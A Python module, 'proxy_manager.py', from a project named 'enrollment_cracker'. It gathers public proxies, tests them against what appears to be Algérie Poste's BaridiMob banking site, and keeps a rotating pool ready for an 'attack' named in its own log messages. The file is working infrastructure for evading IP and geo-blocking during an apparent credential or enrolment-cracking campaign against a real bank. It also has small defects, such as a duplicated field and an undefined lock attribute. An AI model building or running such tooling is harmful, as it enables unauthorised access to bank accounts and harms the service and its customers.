# enrollment_cracker/proxy_manager.py
"""
Advanced Proxy Manager with:
- Source banning (30% dead → ban source 1h)
- Working proxy persistence (workingproxys.txt)
- Concurrent start (fetch + attack in parallel)
- Periodic refresh from non-banned sources
"""
import aiohttp
import asyncio
import socket
import random
import time
import os
import json
from typing import List, Dict, Optional, Tuple, Set
from dataclasses import dataclass, field
from collections import defaultdict
from config import (
    HTTP_PROXY_SOURCES,
    SOCKS4_PROXY_SOURCES,
    SOCKS5_PROXY_SOURCES,
    TARGET_URL,
    TIMEOUT,
    WORKING_PROXIES_FILE,
    MIN_WORKING_PROXIES,
    SOURCE_BAN_THRESHOLD,
    SOURCE_BAN_DURATION,
    PROXY_REFRESH_INTERVAL,
    PROXY_CHECK_TIMEOUT,
    MOBILE_API_URL,
    CONCURRENCY,
    VERBOSE,
    SOURCE_STATS_FILE,
    WORKING_PROXIES_FILE,
    DEAD_PROXIES_FILE,
    BLACKLISTED_PROXIES_FILE
)
from utils import C, StaticResolver
from logger import log_proxy_event


@dataclass
class Proxy:
    address: str      # ip:port
    protocol: str     # http, socks4, socks5
    source_url: str = ""
    response_time: float = 0.0
    last_used: float = 0.0
    fail_count: int = 0
    success_count: int = 0
    success_count: int = 0
    last_checked: float = 0.0
    country: str = "N/A"

    @property
    def url(self) -> str:
        return f"{self.protocol}://{self.address}"

    @property
    def score(self) -> float:
        if self.success_count + self.fail_count == 0:
            return 0.5
        success_rate = self.success_count / (self.success_count + self.fail_count)
        speed_score = max(0, 1 - (self.response_time / 10))
        return (success_rate * 0.7) + (speed_score * 0.3)


@dataclass
class SourceStats:
    url: str
    total_fetched: int = 0
    total_working: int = 0
    total_dead: int = 0
    banned_until: float = 0.0
    ban_count: int = 0
    is_permanent: bool = False

    @property
    def is_banned(self) -> bool:
        if self.is_permanent:
            return True
        return time.time() < self.banned_until

    @property
    def dead_ratio(self) -> float:
        total = self.total_working + self.total_dead
        if total == 0:
            return 0.0
        return self.total_dead / total

    def to_dict(self):
        return {
            'url': self.url,
            'total_fetched': self.total_fetched,
            'total_working': self.total_working,
            'total_dead': self.total_dead,
            'banned_until': self.banned_until,
            'ban_count': self.ban_count,
            'is_permanent': self.is_permanent
        }

    @classmethod
    def from_dict(cls, data):
        return cls(**data)



class ProxyManager:
    def __init__(self):
        self.proxies: Dict[str, Proxy] = {}
        self.working_proxies: List[str] = []
        self.lock = asyncio.Lock()
        self._sync_lock = asyncio.Lock()
        self._check_semaphore = asyncio.Semaphore(CONCURRENCY)
        self._refresh_task = None
        self._stop_event = asyncio.Event()
        self._active_tasks: set = set()  # Track all active check tasks for clean shutdown

        # Source tracking
        self.source_stats: Dict[str, SourceStats] = {}
        self._source_proxies: Dict[str, Set[str]] = defaultdict(set)  # source → set of proxy addresses
        self.country_stats: Dict[str, Dict[str, int]] = defaultdict(lambda: {'total': 0, 'failed': 0, 'banned': False})

        # Stats
        self.total_sources = 0
        self.banned_sources = 0
        self.total_fetched = 0
        self.dead_proxies: set = set()
        self.blacklisted_proxies: set = set()
        
        # Config
        self.min_working = MIN_WORKING_PROXIES

        # Session for checking (Reused to avoid resource exhaustion)
        self._checker_connector = aiohttp.TCPConnector(
            ssl=False, 
            limit=CONCURRENCY,
            resolver=StaticResolver()
        )
        self._checker_session = aiohttp.ClientSession(
            connector=self._checker_connector,
            timeout=aiohttp.ClientTimeout(total=PROXY_CHECK_TIMEOUT + 4)
        )

        # Persistence
        self._load_source_stats()
        self._persistence_task = asyncio.create_task(self._persistence_loop())

    # ===========================
    # WORKING PROXY PERSISTENCE
    # ===========================

    def _load_working_proxies(self):
        """Load previously saved working proxies from file."""
        if not os.path.exists(WORKING_PROXIES_FILE):
            return 0

        count = 0
        try:
            with open(WORKING_PROXIES_FILE, 'r') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue

                    # Robust parsing for workingproxys.txt
                    # Supports: protocol://ip:port or ip:port
                    addr = line
                    protocol = 'http'
                    
                    if '://' in line:
                        protocol, addr = line.split('://', 1)
                    
                    # Clean address (remove any trailing junk/auth)
                    if ':' in addr:
                        parts = addr.split(':')
                        if len(parts) >= 2:
                            clean_addr = f"{parts[0]}:{parts[1]}"
                            if clean_addr not in self.proxies:
                                self.proxies[clean_addr] = Proxy(
                                    address=clean_addr,
                                    protocol=protocol.lower(),
                                    source_url='workingproxys.txt'
                                )
                                count += 1
        except Exception:
            pass
        return count

    def _save_working_proxies(self):
        """Save current working proxies to file."""
        self._save_proxies_to_file(WORKING_PROXIES_FILE, self.working_proxies, "Working")

    def _save_proxies_to_file(self, filename: str, proxy_list: List[str] or set, label: str):
        """Helper to save a list of proxy addresses to a file."""
        try:
            with open(filename, 'w') as f:
                f.write(f"# Updated: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"# {label} proxies: {len(proxy_list)}\n")
                for addr in proxy_list:
                    proxy = self.proxies.get(addr)
                    if proxy:
                        f.write(f"{proxy.protocol}://{addr}\n")
                    else:
                        # Fallback for proxies not in memory (e.g. from static list)
                        f.write(f"http://{addr}\n")
        except Exception:
            pass

    # ===========================
    # SOURCE STATS PERSISTENCE
    # ===========================

    def _load_source_stats(self):
        """Load source stats from JSON file."""
        if not os.path.exists(SOURCE_STATS_FILE):
            return
        try:
            with open(SOURCE_STATS_FILE, 'r') as f:
                data = json.load(f)
                for url, stats_data in data.items():
                    self.source_stats[url] = SourceStats.from_dict(stats_data)
                    if self.source_stats[url].is_permanent:
                        self.banned_sources += 1
                    elif self.source_stats[url].is_banned:
                        self.banned_sources += 1
        except Exception:
            pass

    def _save_source_stats(self):
        """Save source stats to JSON file."""
        try:
            os.makedirs(os.path.dirname(SOURCE_STATS_FILE), exist_ok=True)
            with open(SOURCE_STATS_FILE, 'w') as f:
                data = {url: stats.to_dict() for url, stats in self.source_stats.items()}
                json.dump(data, f, indent=4)
        except Exception:
            pass

    # ===========================
    # SOURCE BANNING
    # ===========================

    def _init_source_stats(self, url: str):
        """Initialize stats for a source if not exists."""
        if url not in self.source_stats:
            self.source_stats[url] = SourceStats(url=url)

    def _check_and_ban_source(self, source_url: str):
        """Ban source if dead ratio exceeds threshold. Permanent ban after 4 infractions."""
        stats = self.source_stats.get(source_url)
        if not stats or stats.is_permanent:
            return

        total = stats.total_working + stats.total_dead
        # Threshold: 30% dead after at least 10 proxies checked
        if total >= 10 and stats.dead_ratio >= SOURCE_BAN_THRESHOLD:
            if not stats.is_banned:
                stats.ban_count += 1
                if stats.ban_count >= 4:
                    stats.is_permanent = True
                    print(f"  {C.RED}🚫 Source PERMANENTLY banned: {source_url}{C.RESET}")
                else:
                    stats.banned_until = time.time() + SOURCE_BAN_DURATION
                    h = SOURCE_BAN_DURATION // 3600
                    print(f"  {C.YELLOW}⚠️  Source banned for {h}h (Infraction {stats.ban_count}/4): {source_url}{C.RESET}")
                
                self.banned_sources += 1
                self._save_source_stats()

    def _is_source_banned(self, url: str) -> bool:
        stats = self.source_stats.get(url)
        if stats and stats.is_banned:
            return True
        return False

    # ===========================
    # FETCHING
    # ===========================

    async def fetch_all_proxies(self, include_saved=True):
        """Fetch proxies from all non-banned sources + saved file."""
        if include_saved:
            saved = self._load_working_proxies()
            if saved > 0:
                print(f"  [LOAD] Loaded {saved} previously saved proxies")
            
            from config import JUMP_START_PROXIES
            for p_url in JUMP_START_PROXIES:
                addr = self._clean_address(p_url)
                protocol = p_url.split('://')[0] if '://' in p_url else 'http'
                if addr not in self.proxies:
                    self.proxies[addr] = Proxy(address=addr, protocol=protocol, source_url='jump-start')

        all_sources = []
        for url in HTTP_PROXY_SOURCES:
            if not self._is_source_banned(url):
                all_sources.append((url, 'http'))
        for url in SOCKS4_PROXY_SOURCES:
            if not self._is_source_banned(url):
                all_sources.append((url, 'socks4'))
        for url in SOCKS5_PROXY_SOURCES:
            if not self._is_source_banned(url):
                all_sources.append((url, 'socks5'))

        self.total_sources = len(all_sources)
        banned = len(HTTP_PROXY_SOURCES) + len(SOCKS4_PROXY_SOURCES) + len(SOCKS5_PROXY_SOURCES) - self.total_sources

        print(f"  [NET] Fetching from {self.total_sources} sources ({banned} banned)...")

        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=15), 
            connector=aiohttp.TCPConnector(ssl=False, resolver=StaticResolver())
        ) as session:
            # Fetch in batches of 50 to avoid overwhelming
            batch_size = 50
            for i in range(0, len(all_sources), batch_size):
                batch = all_sources[i:i + batch_size]
                tasks = [self._fetch_source(session, url, protocol) for url, protocol in batch]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                for res in results:
                    if isinstance(res, list) and res:
                         print(f"    [+] Fetched {len(res)} proxies", end="\r", flush=True)

        total = len(self.proxies)
        print() # Newline after progress
        self.total_fetched = total
        print(f"  [BOX] Total unique proxies: {total:,}")
        return total

    async def _fetch_source(self, session, url: str, protocol: str) -> List[str]:
        """Fetch proxies from a single source."""
        self._init_source_stats(url)
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=5), ssl=False) as response:
                if response.status == 200:
                    text = await response.text()
                    lines = text.strip().splitlines()
                    valid = []

                    # Handle GeoNode JSON API
                    if 'geonode.com' in url:
                        try:
                            data = json.loads(text)
                            for p in data.get('data', []):
                                ip = p.get('ip', '')
                                port = p.get('port', '')
                                if ip and port:
                                    addr = f"{ip}:{port}"
                                    if addr not in self.proxies:
                                        proto = p.get('protocols', [protocol])[0] if p.get('protocols') else protocol
                                        self.proxies[addr] = Proxy(address=addr, protocol=proto, source_url=url)
                                        valid.append(addr)
                                        self._source_proxies[url].add(addr)
                            self.source_stats[url].total_fetched = len(valid)
                            return valid
                        except (json.JSONDecodeError, KeyError):
                            pass

                    for line in lines:
                        line = line.strip()
                        if not line or len(line) < 7: continue
                        
                        # Handle lines like: socks5://1.2.3.4:8080 or 1.2.3.4:8080:user:pass
                        local_proto = protocol
                        addr_part = line
                        
                        if '://' in line:
                            parts = line.split('://', 1)
                            local_proto = parts[0].lower()
                            addr_part = parts[1]
                        
                        # Extract IP:PORT
                        if ':' in addr_part:
                            parts = addr_part.split(':')
                            if len(parts) >= 2 and parts[1].isdigit():
                                address = f"{parts[0]}:{parts[1]}"
                                if address not in self.proxies:
                                    self.proxies[address] = Proxy(
                                        address=address,
                                        protocol=local_proto,
                                        source_url=url,
                                    )
                                    valid.append(address)
                                    self._source_proxies[url].add(address)
                    self.source_stats[url].total_fetched = len(valid)
                    return valid
        except Exception:
            pass
        return []

    # ===========================
    # CHECKING / VERIFICATION
    # ===========================

    async def check_proxies(self, sample_size: int = 5000, target_working: int = 2000,
                            threshold: int = None, threshold_event: asyncio.Event = None):
        """
        Check proxies for functionality.
        Updates source stats and triggers banning as needed.
        
        Args:
            threshold: If set, signal threshold_event when this many total working proxies are found.
            threshold_event: The event to signal.
        """
        all_addresses = list(self.proxies.keys())
        if len(all_addresses) > sample_size:
            sample = random.sample(all_addresses, sample_size)
        else:
            sample = all_addresses

        # Prioritize saved proxies: put them at the front of the queue
        sample.sort(key=lambda x: 0 if self.proxies.get(x) and self.proxies[x].source_url == 'workingproxys.txt' else 1)

        working = []
        checked = 0
        source_results = defaultdict(lambda: {'ok': 0, 'dead': 0})
        queue = asyncio.Queue()
        
        for addr in sample:
            queue.put_nowait(addr)

        async def worker():
            nonlocal checked
            while not self._stop_event.is_set():
                try:
                    addr = queue.get_nowait()
                except asyncio.QueueEmpty:
                    break

                addr, is_working, response_time = await self._check_single_proxy(addr)
                
                # Deep Check for saved proxies or periodically for all
                proxy = self.proxies.get(addr)
                if is_working and proxy and (proxy.source_url == 'workingproxys.txt' or checked % 10 == 0):
                    # verify against real target
                    is_working = await self._check_target_connectivity(addr, proxy.protocol)
                
                checked += 1
                proxy = self.proxies.get(addr)
                if proxy:
                    src = proxy.source_url
                    if is_working:
                        working.append(addr)
                        proxy.success_count += 1
                        proxy.response_time = response_time
                        proxy.last_checked = time.time()
                        source_results[src]['ok'] += 1
                        log_proxy_event(addr, "Working")
                    else:
                        proxy.fail_count += 1
                        source_results[src]['dead'] += 1
                        async with self.lock:
                            if addr not in self.dead_proxies:
                                self.dead_proxies.add(addr)
                                log_proxy_event(addr, "Dead")

                # Periodically update working list and check threshold (every 50 proxies)
                if checked % 50 == 0:
                    async with self.lock:
                        existing_set = set(self.working_proxies)
                        new_set = set(working)
                        self.working_proxies = list(existing_set | new_set)
                        
                        # Silent update (internal state only)

                        if threshold and threshold_event and not threshold_event.is_set():
                            # Show minimal progress only during initial threshold phase
                            print(f"\r  [SCAN] Checking: {checked}/{len(sample)} | Working: {len(self.working_proxies)}", end="", flush=True)
                            if len(self.working_proxies) >= threshold:
                                threshold_event.set()
                                print(f"\n  [OK] Threshold reached: {len(self.working_proxies)} proxies ready.")

        # Spawn workers
        worker_count = min(CONCURRENCY, len(sample))
        tasks = [asyncio.create_task(worker()) for _ in range(worker_count)]
        self._active_tasks.update(tasks)
        
        try:
            await asyncio.gather(*tasks)
        finally:
            self._active_tasks.difference_update(tasks)

        print()  # newline after progress

        # Update source stats and ban bad sources
        for src, counts in source_results.items():
            if src in self.source_stats:
                self.source_stats[src].total_working += counts['ok']
                self.source_stats[src].total_dead += counts['dead']
                self._check_and_ban_source(src)

        # Update working list
        async with self.lock:
            existing_set = set(self.working_proxies)
            new_set = set(working)
            self.working_proxies = list(existing_set | new_set)
            if threshold and threshold_event and not threshold_event.is_set():
                if len(self.working_proxies) >= threshold:
                    threshold_event.set()

        # Save to file
        self._save_working_proxies()

        return len(self.working_proxies)


    async def _check_target_connectivity(self, addr: str, protocol: str) -> bool:
        """Check if the proxy can actually reach the real target domain."""
        try:
            proxy_url = f"{protocol}://{addr}"
            async with self._checker_session.get(
                "https://baridimob.poste.dz/", 
                proxy=proxy_url,
                timeout=aiohttp.ClientTimeout(total=8),
                ssl=False,
            ) as resp:
                await resp.read() # Consume body to prevent unclosed connection
                
                if resp.status == 200:
                    return True
                elif resp.status == 403:
                    if VERBOSE:
                         print(f"{C.YELLOW}  [Target Blocked] 403 Forbidden: {addr} (Likely wrong Geo){C.RESET}")
                return False
        except:
            return False

    async def _check_single_proxy(self, address: str) -> Tuple[str, bool, float]:
        """Check if a single proxy works by connecting to the target."""
        proxy = self.proxies.get(address)
        if not proxy:
            return (address, False, 0.0)

        async with self._check_semaphore:
            if self._stop_event.is_set():
                return (address, False, 0.0)
            
            start = time.time()
            elapsed = 0.0
            is_working = False
            
            # Target to verify against (Strict Mode)
            CHECK_URL = "https://baridimob.poste.dz/"

            try:
                # SOCKS Check
                if proxy.protocol in ("socks4", "socks5"):
                    from aiohttp_socks import ProxyConnector
                    try:
                        connector = ProxyConnector.from_url(proxy.url, ssl=False, rdns=True)
                        async with aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=PROXY_CHECK_TIMEOUT)) as session:
                            async with session.get(CHECK_URL, ssl=False) as response:
                                await response.read()
                                if response.status == 200:
                                    is_working = True
                                    elapsed = time.time() - start
                    except Exception:
                         pass
                
                # HTTP Check
                else:
                    try:
                        async with self._checker_session.get(
                            CHECK_URL,
                            proxy=proxy.url,
                            ssl=False,
                            timeout=aiohttp.ClientTimeout(total=PROXY_CHECK_TIMEOUT)
                        ) as response:
                            await response.read()
                            if response.status == 200:
                                is_working = True
                                elapsed = time.time() - start
                            elif response.status == 403:
                                if VERBOSE:
                                     print(f"{C.YELLOW}  [Target Blocked] 403 Forbidden: {address}{C.RESET}")
                    except Exception:
                        pass
                
                # If Working -> Get Country Info
                if is_working:
                     from config import SHOW_COUNTRY_INFO
                     if SHOW_COUNTRY_INFO and proxy.country == "N/A":
                        try:
                            # Use plain IP for lookup, no proxy needed for this check
                            ip = address.split(':')[0]
                            async with self._checker_session.get(f"http://ip-api.com/line/{ip}?fields=countryCode", timeout=3) as geo_resp:
                                if geo_resp.status == 200:
                                    country_code = (await geo_resp.text()).strip()
                                    proxy.country = country_code
                                    
                                    # Update Country Stats (Success)
                                    self.country_stats[country_code]['total'] += 1
                                    
                                    if VERBOSE:
                                        print(f"{C.GREEN}[Working] {address} | Country: {country_code} | {elapsed:.2f}s{C.RESET}")
                        except Exception:
                             pass
                     elif VERBOSE:
                          print(f"{C.GREEN}[Working] {address} | {elapsed:.2f}s{C.RESET}")

                     return (address, True, elapsed)
                
                # Check for Country Ban on verified failure (403)
                # But we don't know the country unless we check IP! 
                # Catch-22: We can't ban a country if we don't know it.
                # Only way is if we know the country BEFORE check, which IP-API allows.
                # However, doing IP lookup on every failed proxy is too slow/expensive.
                # Compromise: We only ban countries that passed at least ONCE but then failed heavily?
                # No, better logic: If we successfully identified a country for a working proxy, track it.
                # For failed proxies, we assume Unknown.
                
                return (address, False, 0.0)

            except asyncio.CancelledError:
                return (address, False, 0.0)
            except Exception:
                return (address, False, 0.0)

    # ===========================
    # START WITH MINIMUM PROXIES
    # ===========================

    async def start_with_minimum(self, ready_event: asyncio.Event = None):
        """
        Fetch, then start checking in background.
        Signals ready_event as soon as MIN_WORKING_PROXIES are found.
        Then starts periodic refresh loop.
        """
        print(f"\n  ⏳  Target: {MIN_WORKING_PROXIES} working proxies before starting attack\n")

        # Step 1: Fetch all
        await self.fetch_all_proxies(include_saved=True)

        # Step 2: Start background check task
        # We check everything we fetched
        self._active_tasks.add(asyncio.create_task(self.check_proxies(
            sample_size=len(self.proxies),
            target_working=len(self.proxies),
            threshold=MIN_WORKING_PROXIES,
            threshold_event=ready_event
        )))

        # Step 3: Wait for minimum (or timeout)
        if ready_event:
            try:
                # If we already have enough from saved file, event might be set already inside check_proxies
                # but we need to wait a bit if not
                if len(self.working_proxies) < MIN_WORKING_PROXIES:
                    await asyncio.wait_for(ready_event.wait(), timeout=300)
                else:
                    ready_event.set()
            except asyncio.TimeoutError:
                print(f"\n  ⚠️   Timed out waiting for {MIN_WORKING_PROXIES} proxies. Proceeding with {len(self.working_proxies)}...")
                ready_event.set()

        # Step 3: Start periodic refresh in background
        self._refresh_task = asyncio.create_task(self._periodic_refresh())

    async def _periodic_refresh(self):
        """Periodically re-fetch and re-verify proxies."""
        while not self._stop_event.is_set():
            try:
                await asyncio.sleep(PROXY_REFRESH_INTERVAL)

                # Re-fetch from non-banned sources
                print(f"\n  🔄  Refreshing proxies...")
                await self.fetch_all_proxies(include_saved=False)

                # Re-verify a sample
                await self.check_proxies(sample_size=300, target_working=100)

                # Count banned sources
                banned = sum(1 for s in self.source_stats.values() if s.is_banned)
                print(f"  [STATS] Working: {len(self.working_proxies)} | Banned sources: {banned}")

            except asyncio.CancelledError:
                break
            except Exception:
                pass

    # ===========================
    # PROXY RETRIEVAL
    # ===========================

    async def get_proxy(self) -> Optional[Proxy]:
        async with self.lock:
            if not self.working_proxies:
                return None
            addr = random.choice(self.working_proxies)
            proxy = self.proxies.get(addr)
            if proxy:
                proxy.last_used = time.time()
            return proxy

    async def get_proxy_for_requests(self) -> Optional[Dict[str, str]]:
        proxy = await self.get_proxy()
        if not proxy:
            return None

        if proxy.protocol == "http" or proxy.protocol == "https":
            return {"http": f"{proxy.protocol}://{proxy.address}", "https": f"{proxy.protocol}://{proxy.address}"}
        elif proxy.protocol == "socks4":
            return {"http": f"socks4://{proxy.address}", "https": f"socks4://{proxy.address}"}
        elif proxy.protocol == "socks5":
            return {"http": f"socks5://{proxy.address}", "https": f"socks5://{proxy.address}"}
        return None

    def get_proxy_sync(self) -> Optional[Dict[str, str]]:
        """Synchronous version for threading."""
        pool = self.working_proxies
        if not pool:
            return None

        addr = random.choice(pool)
        proxy = self.proxies.get(addr)
        if not proxy:
            return None

        if proxy.protocol == "http" or proxy.protocol == "https":
            return {"http": f"{proxy.protocol}://{proxy.address}", "https": f"{proxy.protocol}://{proxy.address}"}
        elif proxy.protocol == "socks4":
            return {"http": f"socks4://{proxy.address}", "https": f"socks4://{proxy.address}"}
        elif proxy.protocol == "socks5":
            return {"http": f"socks5://{proxy.address}", "https": f"socks5://{proxy.address}"}
        return None

    def report_success(self, address: str):
        """Report a successful request using this proxy."""
        addr = self._clean_address(address)
        if addr in self.proxies:
            proxy = self.proxies[addr]
            proxy.success_count += 1
            proxy.fail_count = 0  # Reset on success
            proxy.last_used = time.time()

    def report_failure(self, address: str, immediate: bool = False):
        """Report a failed request using this proxy."""
        addr = self._clean_address(address)
        if addr in self.proxies:
            proxy = self.proxies[addr]
            proxy.fail_count += (3 if immediate else 1)
            
            if proxy.fail_count >= 3:
                # Use sync removal for safety when called from sync context
                self.remove_bad_proxy_sync(addr, immediate=immediate)

    # ===========================
    # REMOVAL
    # ===========================

    def _clean_address(self, address: str) -> str:
        """Strip protocol and trailing junk from an address/URL."""
        if '://' in address:
            address = address.split('://', 1)[1]
        
        # Remove trailing slashes or junk
        address = address.split('/')[0].strip()
        
        # Keep only ip:port
        if ':' in address:
            parts = address.split(':')
            if len(parts) >= 2:
                return f"{parts[0]}:{parts[1]}"
        return address

    async def remove_bad_proxy(self, address: str, immediate: bool = False):
        address = self._clean_address(address)
        async with self._lock:
            if address in self.proxies:
                self.proxies[address].fail_count += (3 if immediate else 1)
                
                # Check threshold for removal
                if self.proxies[address].fail_count >= 3:
                     # Remove from working list
                     if address in self.working_proxies:
                         try:
                             self.working_proxies.remove(address)
                         except ValueError:
                             pass
                     
                     # Add to dead list
                     if address not in self.dead_proxies:
                         self.dead_proxies.add(address)
                         log_proxy_event(address, "Dead")
                     
                     # Remove from main tracking to save memory if very bad
                     if immediate:
                         del self.proxies[address]

    def remove_bad_proxy_sync(self, address: str, immediate: bool = False):
        address = self._clean_address(address)
        if address in self.proxies:
            self.proxies[address].fail_count += (3 if immediate else 1)
            if self.proxies[address].fail_count >= 3:
                if address in self.working_proxies:
                    try:
                        self.working_proxies.remove(address)
                        self._save_working_proxies()
                    except ValueError:
                        pass
                
                if address not in self.blacklisted_proxies:
                    self.blacklisted_proxies.add(address)
                    self._save_proxies_to_file(BLACKLISTED_PROXIES_FILE, self.blacklisted_proxies, "Blacklisted")
                
                try:
                    del self.proxies[address]
                except KeyError:
                    pass

    # ===========================
    # CLEANUP
    # ===========================

    async def _persistence_loop(self):
        """Periodically save all state lists to files every 10 seconds."""
        while not self._stop_event.is_set():
            try:
                await asyncio.sleep(10)
                async with self.lock:
                    self._save_working_proxies()
                    self._save_proxies_to_file(DEAD_PROXIES_FILE, self.dead_proxies, "Dead")
                    self._save_proxies_to_file(BLACKLISTED_PROXIES_FILE, self.blacklisted_proxies, "Blacklisted")
                    self._save_source_stats()
            except asyncio.CancelledError:
                break
            except Exception:
                pass

    async def stop(self):
        """Cleanup resources and stop background tasks."""
        self._stop_event.set()
        
        # Cancel primary tasks
        if self._refresh_task:
            self._refresh_task.cancel()
        if self._persistence_task:
            self._persistence_task.cancel()
        
        # Cancel all active checking workers
        if self._active_tasks:
            for task in self._active_tasks:
                if not task.done():
                    task.cancel()
            
            # Wait for them to clean up (with timeout)
            try:
                await asyncio.wait(list(self._active_tasks), timeout=2.0)
            except:
                pass

        # Final save
        async with self.lock:
            try:
                self._save_working_proxies()
                self._save_proxies_to_file(DEAD_PROXIES_FILE, list(self.dead_proxies), "Dead")
                self._save_proxies_to_file(BLACKLISTED_PROXIES_FILE, list(self.blacklisted_proxies), "Blacklisted")
                self._save_source_stats()
            except:
                pass
        
        # Stop persistent session
        if self._checker_session and not self._checker_session.closed:
            await self._checker_session.close()
        if self._checker_connector and not self._checker_connector.closed:
            await self._checker_connector.close()
            
        print(f"\n  👋  ProxyManager shutdown complete.")

    # Legacy compatibility
    async def fetch_proxies(self):
        await self.fetch_all_proxies()
        await self.check_proxies(sample_size=500, target_working=MIN_WORKING_PROXIES)
